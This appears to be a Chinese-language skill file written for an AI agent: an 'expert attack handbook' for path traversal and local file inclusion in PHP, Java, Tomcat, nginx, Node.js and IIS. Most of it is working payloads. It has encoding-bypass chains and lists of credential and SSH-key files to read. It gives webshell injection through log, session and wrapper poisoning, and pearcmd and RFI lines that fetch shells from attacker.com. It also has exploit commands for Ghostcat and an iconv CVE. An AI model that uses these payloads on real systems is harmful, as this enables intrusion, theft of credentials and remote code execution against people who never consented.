---
name: path-traversal-lfi
description: >-
  路径遍历与 LFI 手册。当文件路径、下载端点、include 操作、归档解压或 wrapper 行为可能暴露文件系统控制权时使用。
---

# SKILL: 路径遍历 / 本地文件包含（LFI）— 专家攻击手册

> **AI 加载说明**：专家级路径遍历与 LFI 技术。涵盖编码绕过序列、操作系统差异、过滤器绕过、PHP wrapper 利用、日志投毒到 RCE，以及路径遍历（仅读取）与 LFI（代码执行）之间的关键区别。基础模型容易遗漏编码链与 RCE 升级路径。

## 0. 相关路由

在深入利用之前，你可以先加载：

- [upload insecure files](../upload-insecure-files/SKILL.md)，当主要攻击面是上传工作流而非 include 或读取原语时
- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md)，当目标是 **Java 后端**（Spring、Jetty、Undertow、Vert.x）且标准 `../`、`%2e%2e`、`%252e` 链被 WAF 拦截时 — Ghost Bits 将 `.` 替换为 `阮`（U+962E），并将 `/` 替换为 `阯`（U+962F），通过 Spring CVE-2025-41242 和 Jetty `%2>` 十六进制折叠重新启用遍历

### 第一轮遍历链

```text
../etc/passwd
../../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
..\\..\\..\\windows\\win.ini
```

---

## 1. 核心概念

**路径遍历**：通过 `../` 序列逃逸预期目录来读取任意文件。
**LFI**：在 PHP 中，当用户输入控制 `include()`/`require()` 时 — 文件会被作为 PHP 代码**执行**，而不仅仅是被读取。

```
http://target.com/index.php?page=home
→ Opens: /var/www/html/pages/home.php

Traversal attack:
http://target.com/index.php?page=../../../../etc/passwd
→ Opens: /etc/passwd
```

---

## 2. 遍历序列变体

过滤策略决定了应使用哪种编码：

### 基础
```
../../../etc/passwd
..\..\..\windows\system32\drivers\etc\hosts  (Windows)
```

### URL 编码
```
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd     ← %2f = '/'
%2e%2e%5c%2e%2e%5c%2e%2e%5c                  ← %5c = '\'
```

### 双重 URL 编码（服务端解码一次，过滤器在解码前检查）
```
%252e%252e%252f%252e%252e%252f  ← %25 = %, double-encoded %2e
..%252f..%252fetc%252fpasswd
```

### Unicode / 超长 UTF-8
```
..%c0%af..%c0%af     ← overlong UTF-8 encoding of '/'
..%c1%9c..%c1%9c     ← overlong UTF-8 encoding of '\'
..%ef%bc%8f          ← fullwidth solidus '／'
```

### 混合编码
```
..%2F..%2Fetc%2Fpasswd
....//....//etc/passwd   ← double-dot with slash (filter strips single ../)
```

### 过滤器剥离 `../`（因此 `../` 在剥离后变为 `../`）
```
....//          ← becomes ../ after filter strips ../
..././          ← becomes ../ after filter strips ./
```

### 空字节注入（旧版 PHP < 5.3.4）
```
../../../../etc/passwd%00.jpg   ← %00 truncates string, strips .jpg extension
../../../../etc/passwd%00.php
```

---

## 3. 目标文件与升级目标

### Linux
```
/etc/passwd                  ← user list (usernames, UIDs)
/etc/shadow                  ← password hashes (requires root-level file read)
/etc/hosts                   ← internal hostnames → pivot targets
/etc/hostname                ← server hostname
/proc/self/environ           ← process environment (DB creds, API keys!)
/proc/self/cmdline           ← process command line
/proc/self/fd/0              ← stdin file descriptor
/proc/[pid]/maps             ← memory maps (loaded libraries with paths)
/var/log/apache2/access.log  ← for log poisoning
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/auth.log            ← SSH attempt log
/var/mail/www-data            ← email for www-data user
/home/USER/.ssh/id_rsa       ← SSH private key
/home/USER/.ssh/authorized_keys
/home/USER/.bash_history     ← command history (credentials!)
/home/USER/.aws/credentials  ← AWS keys
/tmp/sess_SESSIONID          ← PHP session files (if session.save_path=/tmp)
```

### Web 应用配置文件
```
/var/www/html/.env           ← Laravel/Node.js env vars
/var/www/html/config.php     ← PHP config
/var/www/html/wp-config.php  ← WordPress DB credentials
/etc/apache2/sites-enabled/  ← Apache vhosts
/etc/nginx/sites-enabled/    ← Nginx config
/usr/local/etc/nginx/nginx.conf
```

### Windows
```
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\Windows\System32\config\SAM          ← NTLM hashes (often locked)
C:\inetpub\wwwroot\web.config           ← ASP.NET DB connection strings
C:\inetpub\wwwroot\global.asa
C:\xampp\htdocs\wp-config.php
C:\Users\Administrator\.ssh\id_rsa
C:\ProgramData\MySQL\MySQL Server 8\my.ini  ← MySQL config
```

---

## 4. PHP LFI → RCE 技术

### 日志投毒（当日志可访问时最可靠）
**步骤 1**：通过 User-Agent 将 PHP 代码注入 Apache/Nginx 访问日志：
```http
GET / HTTP/1.1
User-Agent: <?php system($_GET['cmd']); ?>
```
**步骤 2**：通过 LFI 包含日志文件：
```
?page=../../../../var/log/apache2/access.log&cmd=id
```

### SSH 日志投毒
将 PHP payload 作为 SSH 用户名注入：
```bash
ssh '<?php system($_GET["cmd"]); ?>'@target.com
```
然后包含 `/var/log/auth.log`。

### PHP Session 文件投毒
**步骤 1**：在会话存储的参数（例如用户名）中发送 PHP 代码，触发其被存储到会话文件中
**步骤 2**：包含会话文件：
```
?page=../../../../tmp/sess_SESSIONID&cmd=id
```
从 cookie `PHPSESSID` 中查找会话 ID。

### 用于 RCE 的 PHP Wrapper

**`php://expect` wrapper**（需要 `expect` PHP 扩展）：
```
?page=expect://id
```

**`php://input` wrapper**（将 LFI 与 POST body 结合）：
```
POST ?page=php://input
Body: <?php system('id'); ?>
```

**`data://` wrapper**（以 base64 直接注入 PHP）：
```
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=&cmd=id
```
(PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4= = `<?php system($_GET['cmd']); ?>`)

---

## 5. PHP FILTER WRAPPER（读取文件内容）

使用 `php://filter` 对文件内容进行 base64 编码，以避开空字节和二进制数据：
```
?page=php://filter/convert.base64-encode/resource=config.php
?page=php://filter/convert.base64-encode/resource=/etc/passwd
?page=php://filter/read=string.rot13/resource=config.php
?page=php://filter/convert.iconv.UTF-8.UTF-16LE/resource=config.php
```
解码返回的 base64 即可查看文件内容（包括 PHP 源代码）。

**链式过滤器**（通过多次变换绕过输入过滤器）：
```
?page=php://filter/convert.base64-encode|convert.base64-encode/resource=/etc/passwd
```

---

## 6. 远程文件包含（RFI）— 启用时

如果 PHP 的 `allow_url_include = On`（罕见但确实存在）：
```
?page=http://attacker.com/shell.txt
?page=ftp://attacker.com/shell.php
```
托管一个 `shell.txt`，其中包含 `<?php system($_GET['cmd']); ?>`。

---

## 7. 服务器特定的路径截断

PHP 存在历史上的路径长度限制。用 `.` 或 `/./` 填充以截断追加的扩展名：
```
?page=../../../../etc/passwd/./././././././././././............ (255+ chars)
```
当服务端追加 `.php` 时，截断会将其丢弃。

或者，如果 PHP < 5.3.4，使用空字节：
```
?page=../../../../etc/passwd%00
```

---

## 8. 需要测试的参数位置

```
?file=        ?page=        ?include=    ?path=
?doc=         ?view=        ?load=       ?read=
?template=    ?lang=        ?url=        ?src=
?content=     ?site=        ?layout=     ?module=
```

还要测试：HTTP 头、cookie、表单 `action` 值、导入/上传功能。

---

## 9. 过滤器绕过检查清单

当 `../` 被剥离或阻止时：

```
□ Try URL encoding: %2e%2e%2f
□ Try double URL encoding: %252e%252e%252f
□ Try overlong UTF-8: ..%c0%af / ..%ef%bc%8f
□ Try mixed: ..%2F or ..%5C (backslash on Linux)
□ Try redundant sequences: ....// or ..././ (strip once → still ../)
□ Try null byte: /../../../etc/passwd%00
□ Try absolute path: /etc/passwd (if no path prefix added)
□ Try Windows UNC (Windows server): \\127.0.0.1\C$\Windows\win.ini
```

---

## 10. 影响升级路径

```
Path traversal (read arbitrary files)
├── Read /etc/passwd → enumerate users
├── Read /proc/self/environ → find API keys, DB passwords in env
├── Read app config files → find credentials → horizontal movement
├── Read SSH private keys → direct server login
└── Find log paths → Log Poisoning → LFI RCE

LFI (PHP code inclusion)
├── Log poisoning → webshell
├── Session file poisoning → webshell  
├── php://input → direct code execution
├── data:// → direct code execution
└── php://filter → read PHP source code → find more vulnerabilities
```

---

## 11. LFI 到 RCE 的升级路径

| 方法 | 前提条件 | Payload |
|---|---|---|
| 日志投毒（Apache） | LFI + 可读取 Apache access.log | 在 User-Agent 中注入 `<?php system($_GET['c']);?>` → 包含 `/var/log/apache2/access.log` |
| 日志投毒（SSH） | LFI + 可读取 SSH auth.log | 以 `<?php system('id');?>@target` 进行 SSH 登录 → 包含 `/var/log/auth.log` |
| 日志投毒（Mail） | LFI + 可读取邮件日志 | 发送主题含 PHP 的邮件 → 包含 `/var/log/mail.log` |
| /proc/self/fd 暴力枚举 | LFI + Linux | 从 `/proc/self/fd/0` 到 `/proc/self/fd/255` 暴力枚举包含注入内容的已打开文件句柄 |
| /proc/self/environ | LFI + CGI/FastCGI | 在 `User-Agent` 头中注入 PHP → 包含 `/proc/self/environ` |
| iconv CVE-2024-2961 | glibc < 2.39，带 `php://filter` 的 PHP | 通过 `php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT/resource=` 链触发堆溢出 → RCE。工具：cnext-exploits |
| phpinfo() 辅助 | LFI + phpinfo 页面可访问 | 竞态条件：通过 multipart 向 phpinfo 上传临时文件 → 从响应中读取临时路径 → 在清理前包含它 |
| PHP Session | LFI + 会话文件可写 | 通过可控会话变量将 PHP 注入会话 → 包含 `/tmp/sess_SESSIONID` 或 `/var/lib/php/sessions/sess_SESSIONID` |
| 上传竞态 | LFI + 上传端点 | 上传 PHP 文件 → 在服务端校验/删除之前包含它 |

---

## 12. PHP WRAPPER 利用矩阵

### php://filter（最强大，始终优先尝试）

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=index.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
php://filter/zlib.deflate/resource=index.php
```

**过滤器链 RCE**（synacktiv php_filter_chain_generator）：

- 串联多个 `convert.iconv` 过滤器，无需文件上传即可写入任意字节
- 工具：`synacktiv/php_filter_chain_generator` → 生成可写入 PHP 代码的链
- `python3 php_filter_chain_generator.py --chain '<?php system("id");?>'`

**convert.iconv + dechunk oracle**（盲注文件读取）：

- 工具：`synacktiv/php_filter_chains_oracle_exploit`（filters_chain_oracle_exploit）
- 使盲注 LFI 能够逐字符读取文件内容

### php://input

```text
POST vulnerable.php?page=php://input
Body: <?php system('id'); ?>
```

需要 `allow_url_include=On`

### data://

```text
data://text/plain,<?php system('id');?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
data:text/plain,<?php system('id');?>    ← note: no double slash variant also works
```

### phar://

```text
phar://uploaded.phar/test.php
```

触发 phar 元数据的反序列化 → 通过 POP 链实现 RCE（需要上传构造好的 phar 文件，可伪装成 JPEG）

### zip://

```text
zip://uploaded.zip%23shell.php
```

### expect://

```text
expect://id
```

需要 `expect` 扩展（罕见）

---

## 13. PEARCMD LFI 利用

当可以通过 LFI 访问 `pearcmd.php` 时（在 Docker PHP 镜像中很常见）：

| 方法 | Payload |
|---|---|
| config-create | `/?file=pearcmd.php&+config-create+/<?=phpinfo()?>+/tmp/shell.php` |
| man_dir | `/?file=pearcmd.php&+-c+/tmp/shell.php+-d+man_dir=<?=phpinfo()?>+-s+` |
| download | `/?file=pearcmd.php&+download+http://attacker.com/shell.php` |
| install | `/?file=pearcmd.php&+install+http://attacker.com/shell.tgz` |

---

## 14. WINDOWS 特有的 LFI 技术

**FindFirstFile 通配符**（仅 Windows）：

- `<` 匹配任意单个字符，`>` 匹配任意序列（类似于 `?` 和 `*`，但用于文件 API）
- `php<<` 可以匹配 `php5`、`phtml` 等
- `..\..\windows\win.ini` → 使用 `<<` 进行模糊匹配：`..\..\windows\win<<`

---

## 15. 参数命名模式（高频目标）

基于漏洞研究的统计分析：

| 参数名 | 频率 | 语境 |
|---|---|---|
| `filename`、`file`、`path` | 非常高 | 直接文件操作 |
| `page`、`include`、`template` | 高 | 模板/页面包含 |
| `url`、`src`、`href` | 高 | 资源加载 |
| `download`、`read`、`load` | 中 | 文件下载/读取 |
| `dir`、`folder`、`root` | 中 | 目录操作 |
| `hdfile`、`inputFile`、`XFileName` | 低 | CMS/中间件特定 |
| `FileUrl`、`filePath`、`docPath` | 低 | 企业应用特定 |

高频易受攻击端点：

`down.php`, `download.jsp`, `download.asp`, `readfile.php`, `file_download.php`, `getfile.php`, `view.php`

---

## 16. LFI 到 RCE — 升级路径

### 1. /proc/self/fd 暴力枚举
```
# When file upload exists but path is unknown:
# Uploaded files get temporary fd in /proc/self/fd/
# Brute-force fd numbers:
/proc/self/fd/0 through /proc/self/fd/255
# Include the temp file before it's cleaned up
```

### 2. /proc/self/environ 投毒
```
# If User-Agent is reflected in process environment:
GET /vuln.php?page=/proc/self/environ
User-Agent: <?php system($_GET['c']); ?>
```

### 3. 日志投毒
```
# Apache access log:
GET /<?php system($_GET['c']); ?> HTTP/1.1
# Then include: /var/log/apache2/access.log

# SSH auth log (username field):
ssh '<?php system($_GET["c"]); ?>'@target
# Then include: /var/log/auth.log

# Mail log (SMTP subject):
MAIL FROM:<attacker@evil.com>
RCPT TO:<victim@target.com>
DATA
Subject: <?php system($_GET['c']); ?>
.
# Then include: /var/log/mail.log
```

### 4. PHP Session 文件投毒
```
# Set session variable to PHP code:
GET /page.php?lang=<?php system($_GET['c']); ?>
# Session file: /tmp/sess_PHPSESSID or /var/lib/php/sessions/sess_PHPSESSID
# Include the session file
```

### 5. phpinfo() 辅助 LFI
```
# Race condition: upload via phpinfo() temp file
# 1. POST multipart file to phpinfo() page → reveals tmp_name (/tmp/phpXXXXXX)
# 2. Include the temp file before PHP cleans it up
# Requires many concurrent requests (race window ~10ms)
```

### 6. iconv CVE-2024-2961
```
# glibc iconv buffer overflow in PHP filter chains
# Tool: cfreal/cnext-exploits
# Converts LFI to RCE without needing writable paths or log poisoning
```

---

## 17. PHP WRAPPER 利用矩阵

### php://filter（不执行、仅读取文件）
```
# Base64 encode source code:
php://filter/convert.base64-encode/resource=index.php

# ROT13:
php://filter/read=string.rot13/resource=index.php

# Chain multiple filters:
php://filter/convert.iconv.UTF-8.UTF-16/resource=index.php

# Zlib compression:
php://filter/zlib.deflate/resource=index.php

# NEW: Filter chain RCE (synacktiv php_filter_chain_generator)
# Generates chains that write arbitrary content via iconv conversions
# Tool: synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# Produces: php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|...|/resource=php://temp
```

### convert.iconv + dechunk Oracle（盲注文件读取）
```
# Error-based oracle: determine if first byte of file matches a character
# Tool: synacktiv/php_filter_chains_oracle_exploit
# Reads files byte-by-byte through error/behavior differences
```

### data:// Wrapper
```
# Execute arbitrary PHP:
data://text/plain,<?php system('id'); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==

# Bypass when data:// is filtered but data: (without //) works:
data:text/plain,<?php system('id'); ?>
```

### expect:// Wrapper
```
expect://id
expect://ls
# Requires expect extension (rare but check)
```

### php://input
```
POST /vuln.php?page=php://input
Content-Type: application/x-www-form-urlencoded

<?php system('id'); ?>
```

### zip:// 与 phar:// Wrapper
```
# zip://: Upload ZIP containing PHP file
zip:///tmp/upload.zip#shell.php

# phar://: Triggers deserialization of phar metadata!
phar:///tmp/upload.phar/anything
# Create malicious phar with crafted metadata object
# Can chain to RCE via POP gadget chains (like PHP deserialization)
# Phar can be disguised as JPG (polyglot phar-jpg)
```

### wrapwrap（前缀/后缀注入）
```
# Tool: ambionics/wrapwrap
# Adds arbitrary prefix and suffix to file content via filter chains
# Useful for converting file read into XXE, SSRF, or deserialization trigger
```

---

## 18. PEARCMD LFI 到 RCE

当安装了 PEAR 且 `register_argc_argv=On` 时（在 Docker PHP 镜像中很常见）：

```
# Method 1: config-create (write arbitrary content to file)
GET /index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=phpinfo()?>+/tmp/shell.php

# Method 2: man_dir (change docs directory to write path)
GET /index.php?+-c+/tmp/shell.php+-d+man_dir=<?=system($_GET[0])?>+-s+/usr/local/lib/php/pearcmd.php

# Method 3: download (fetch remote file)
GET /index.php?+download+http://attacker.com/shell.php&file=/usr/local/lib/php/pearcmd.php

# Method 4: install (install remote package)
GET /index.php?+install+http://attacker.com/evil.tgz&file=/usr/local/lib/php/pearcmd.php
```

### Windows FindFirstFile 通配符
```
# Windows << and > wildcards in file paths:
# << matches any extension, > matches single char
include("php<<");      # Matches any .php* file
include("shel>");      # Matches shell.php if only 1 char follows
# Useful when exact filename is unknown
```

---

## 19. 参数命名模式与高频端点

### 常见易受攻击的参数名
```
filename    filepath    path        file        url
template    page        include     dir         document
folder      root        pg          lang        doc
conf        data        content     name        src
inputFile   hdfile      XFileName   FileUrl     readfile
```

### 高频易受攻击端点
| 端点模式 | 频率 |
|---|---|
| `down.php` / `download.php` | 非常高 |
| `download.jsp` / `download.do` | 非常高 |
| `download.asp` / `download.aspx` | 高 |
| `readfile.php` / `file.php` | 高 |
| `export` / `report` 端点 | 中 |
| `template` / `preview` 端点 | 中 |

### 绕过技术分布（来自实地研究）
| 技术 | 普遍程度 |
|---|---|
| 绝对路径直接访问 | 最常见 |
| 读取 WEB-INF/web.xml（Java） | 常见 |
| Base64 编码的路径参数 | 中等 |
| 双重 URL 编码 | 中等 |
| UTF-8 超长编码（`%c0%ae`） | 罕见但有效 |
| 空字节截断（`%00`） | 旧版（PHP < 5.3.4） |

---

## 20. JAVA / SPRING 路径遍历

### Spring 资源加载

```java
// Vulnerable patterns — user input flows into resource path
ClassPathResource r = new ClassPathResource(userInput);
getClass().getResourceAsStream("/templates/" + userInput);
servletContext.getResourceAsStream("/WEB-INF/" + userInput);
```

```text
# Read WEB-INF deployment descriptor
GET /download?file=../WEB-INF/web.xml
GET /download?file=../WEB-INF/classes/application.properties
GET /download?file=../WEB-INF/classes/META-INF/persistence.xml

# Spring Boot specific
GET /download?file=../WEB-INF/classes/application.yml
GET /download?file=../WEB-INF/classes/bootstrap.properties
```

### 高价值 Java 目标

```text
/WEB-INF/web.xml                        ← servlet mappings, filter chains, security constraints
/WEB-INF/classes/application.properties  ← DB creds, API keys, Spring config
/WEB-INF/classes/application.yml         ← same, YAML format
/WEB-INF/lib/                            ← application JARs (download for decompilation)
/META-INF/MANIFEST.MF                    ← build metadata, main class
/META-INF/context.xml                    ← Tomcat datasource definitions
```

### Spring MVC `ResourceHttpRequestHandler`

当静态资源通过 `spring.resources.static-locations` 提供时：
```text
GET /static/..%252f..%252fWEB-INF/web.xml
GET /static/..;/..;/WEB-INF/web.xml       ← Tomcat path parameter normalization
```

---

## 21. TOMCAT 特有技巧

### 路径参数规范化（`/..;/`）

Tomcat 将 `;` 视为路径参数分隔符，并在路径解析**之前**剥离从 `;` 到下一个 `/` 之间的所有内容，但上游代理或 WAF 可能不会：

```text
GET /app/..;/manager/html           ← Tomcat resolves to /manager/html
GET /app/..;jsessionid=x/..;/WEB-INF/web.xml
```

**WAF 绕过链**：反向代理将 `/app/..;/manager/html` 视为 `/app/` 下的路径（被允许），但 Tomcat 会把 `..;` 规范化为 `..` 并向上遍历。

### AJP Ghostcat（CVE-2020-1938）

Apache JServ Protocol（AJP，端口 8009）暴露到网络时允许任意文件读取和 JSP 执行：

```text
# Read any file through AJP
python3 ajpShooter.py http://target:8009 /WEB-INF/web.xml read

# Include attacker-controlled file as JSP for execution
python3 ajpShooter.py http://target:8009 / eval --ajp-secret="" \
  -H "javax.servlet.include.request_uri:/anything" \
  -H "javax.servlet.include.servlet_path:/uploads/avatar.txt"
```

**条件**：端口 8009 上的 AJP 连接器可达（Tomcat 默认，在 Docker/内网中通常未设防火墙）。Tomcat 9.0.31 之前 `secretRequired` 未设置。

### Tomcat 双重 URL 解码

```text
GET /%252e%252e/%252e%252e/etc/passwd
```

---

## 22. NGINX ALIAS 配置错误

### 末尾斜杠陷阱

```nginx
# VULNERABLE — missing trailing slash on location
location /assets {
    alias /data/;
}
```

Nginx 会将 `/assets../etc/passwd` 映射为 `/data/../etc/passwd`，再变成 `/etc/passwd`，因为 `alias` 会将精确的 location 前缀（`/assets`）替换为别名路径（`/data/`），而剩余部分中的 `../` 会向上遍历。

```text
GET /assets../etc/passwd HTTP/1.1
GET /assets..%2f..%2fetc%2fpasswd HTTP/1.1
```

**正确配置**：
```nginx
location /assets/ {
    alias /data/;
}
```

### `location` + `alias` 的差一错误

```nginx
location /img {
    alias /var/images;
}
# /img../secret -> /var/images/../secret -> /var/secret
```

规则：使用 `alias` 时，`location` 前缀和别名路径必须要么都以 `/` 结尾，要么都不。

---

## 23. NODE.JS PATH 模块的怪癖

### 带 URL 编码输入的 `path.join()`

```javascript
const path = require('path');

app.get('/files/:name', (req, res) => {
    const filePath = path.join(__dirname, 'uploads', req.params.name);
    res.sendFile(filePath);
});
```

Express 会对 `req.params` 进行 URL 解码，然后再传入 `path.join`：

```text
GET /files/..%2f..%2f..%2fetc%2fpasswd
req.params.name = "../../../etc/passwd" (already decoded)
path.join(__dirname, 'uploads', '../../../etc/passwd') = /etc/passwd
```

### `express.static()` 的怪癖

- 对路径调用 `decodeURIComponent`，然后调用 `path.normalize()`
- 双重编码（`%252e%252e%252f`）在中间件解码一次、随后 `express.static` 再次解码时可实现绕过
- 现代 Node.js（v14+）会拒绝空字节（`%00`），但旧版本可能会截断

### `url.parse()` 与 `new URL()` 的混淆

```javascript
// Legacy: url.parse() does NOT resolve path traversal
const parsed = require('url').parse(userInput);
// parsed.pathname may contain ../

// Modern: new URL() normalizes the path
const parsed = new URL(userInput, 'http://localhost');
// parsed.pathname has ../ resolved
```

混用 `url.parse()` 和 `path.join()` 的应用可能允许 `new URL()` 本会规范化的遍历。

---

## 24. IIS 短文件名枚举（~1 波浪号技巧）

### 概念

Windows NTFS 会生成 8.3 短文件名（例如 `LONGFI~1.TXT`）。IIS 对有效与无效的短名前缀会给出不同响应。

### 检测方法

```text
GET /W~1.ASP HTTP/1.1  -> 404 (name pattern valid)
GET /Z~1.ASP HTTP/1.1  -> 400 (bad request)
```

差异响应会泄露以该前缀开头的文件是否存在。

### 枚举过程

```text
Step 1: /A~1* -> 404 = file starting with A exists
Step 2: /AB~1* -> 404 = file starting with AB exists
Step 3: /ABCDEF~1.A* -> 404 = extension starts with A
```

### 工具

```bash
java -jar iis_shortname_scanner.jar https://target.com/
```

### 影响

- 发现隐藏的备份、配置文件、源代码
- 更小的暴力破解空间：8.3 格式限制了字符集
- 即使禁用了目录列表也能工作
